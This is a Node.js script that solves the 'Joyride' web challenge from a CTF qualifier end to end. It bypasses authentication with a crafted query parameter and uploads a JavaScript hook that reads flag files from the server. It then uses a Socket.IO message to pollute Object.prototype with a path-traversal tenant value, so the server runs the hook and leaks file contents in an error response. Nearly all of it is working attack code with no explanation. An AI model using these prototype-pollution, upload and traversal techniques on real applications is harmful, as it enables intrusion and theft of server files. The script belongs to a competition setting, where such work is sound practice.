#!/usr/bin/env node
// Joyride (0xV01D CTF 2026 Qualifiers) — end-to-end exploit.
// Usage: node solve.mjs https://<instance>.web.voidteamjo.com
// Requires Node 22+ for global fetch, FormData, Blob and WebSocket.

const rawBase = process.argv[2];
if (!rawBase) {
  console.error('usage: node solve.mjs <https://instance.web.voidteamjo.com>');
  process.exit(1);
}
if (typeof WebSocket === 'undefined') {
  console.error('Node 22+ is required (global WebSocket is missing).');
  process.exit(1);
}

const base = rawBase.replace(/\/+$/, '');
const AUTH = 'apiToken%5Buser%5D=x';

function getFlags(text) {
  return [...new Set(text.match(/0xV01D\{[^}\r\n]+\}/g) ?? [])];
}

const hRes = await fetch(base + '/api/holdings?' + AUTH);
const hText = await hRes.text();
if (!hRes.ok) {
  throw new Error('holdings: HTTP ' + hRes.status + ' ' + hText.slice(0, 300));
}
const hJson = JSON.parse(hText);
console.log('[+] session user:', hJson.user);

const flag1 = hJson.holdings.flatMap((row) => getFlags(String(row.note ?? '')))[0];
if (!flag1) throw new Error('no flag in holdings[].note');
console.log('[+] flag1:', flag1);

const tag = ('jr' + Date.now().toString(36) + Math.floor(Math.random() * 0x10000).toString(16))
  .toLowerCase()
  .replace(/[^a-z0-9]/g, '')
  .slice(0, 16);
const filename = tag + '.hook.js';
const tenant = '../../.tmp/uploads/' + tag;

const hook = [
  "const fs = require('fs');",
  "let out = {};",
  "for (const p of ['/flag.txt', '/flag', '/app/flag.txt']) {",
  "  try { out[p] = fs.readFileSync(p, 'utf8'); } catch {}",
  "}",
  "throw new Error('WIN ' + JSON.stringify(out));",
  '',
].join('\n');

const form = new FormData();
form.append('files', new Blob([hook], { type: 'application/javascript' }), filename);
const upload = await fetch(base + '/api/import/upload?' + AUTH, {
  method: 'POST',
  body: form,
  redirect: 'manual',
});
console.log('[+] upload:', upload.status, upload.headers.get('location') ?? '');
await upload.text();
if (upload.status !== 302) throw new Error('upload did not return the expected 302');

function polluteTenant(value) {
  return new Promise((resolve, reject) => {
    const url = base.replace(/^http/, 'ws') + '/socket.io/?EIO=4&transport=websocket';
    const ws = new WebSocket(url);
    let settled = false;
    let connected = false;
    const finish = (err) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      try { ws.close(); } catch {}
      if (err) reject(err); else resolve();
    };
    const timer = setTimeout(() => finish(new Error('Socket.IO timeout')), 15000);

    ws.addEventListener('message', (event) => {
      const msg = String(event.data);
      if (msg === '2') { ws.send('3'); return; } // Engine.IO ping
      if (msg.startsWith('0')) { ws.send('40'); return; } // open -> connect namespace
      if (msg.startsWith('40')) { // namespace connected
        if (connected) return;
        connected = true;
        const payload = { channel: 'portfolio', constructor: { prototype: { tenant: value } } };
        ws.send('42' + JSON.stringify(['subscribe', payload]));
        return;
      }
      if (msg.startsWith('42')) {
        console.log('[+] subscribe:', msg.slice(2, 300));
        finish();
      } else if (msg.startsWith('44')) {
        finish(new Error('Socket.IO connect error: ' + msg));
      }
    });
    ws.addEventListener('error', () => finish(new Error('WebSocket error')));
    ws.addEventListener('close', () => finish(new Error('WebSocket closed before subscribed')));
  });
}

await polluteTenant(tenant);
console.log('[+] Object.prototype.tenant =', tenant);

const leakRes = await fetch(base + '/api/holdings?' + AUTH);
const leakText = await leakRes.text();
console.log('[+] trigger:', leakRes.status);
if (leakRes.status !== 500) {
  throw new Error('trigger expected HTTP 500, got ' + leakRes.status + ': ' + leakText.slice(0, 300));
}

const flag2 = getFlags(leakText).find((f) => f !== flag1);
if (!flag2) {
  console.log(leakText.slice(0, 1000));
  throw new Error('flag2 not found in the 500 response');
}
console.log('[+] flag2:', flag2);
console.log(JSON.stringify({ flag1, flag2 }));
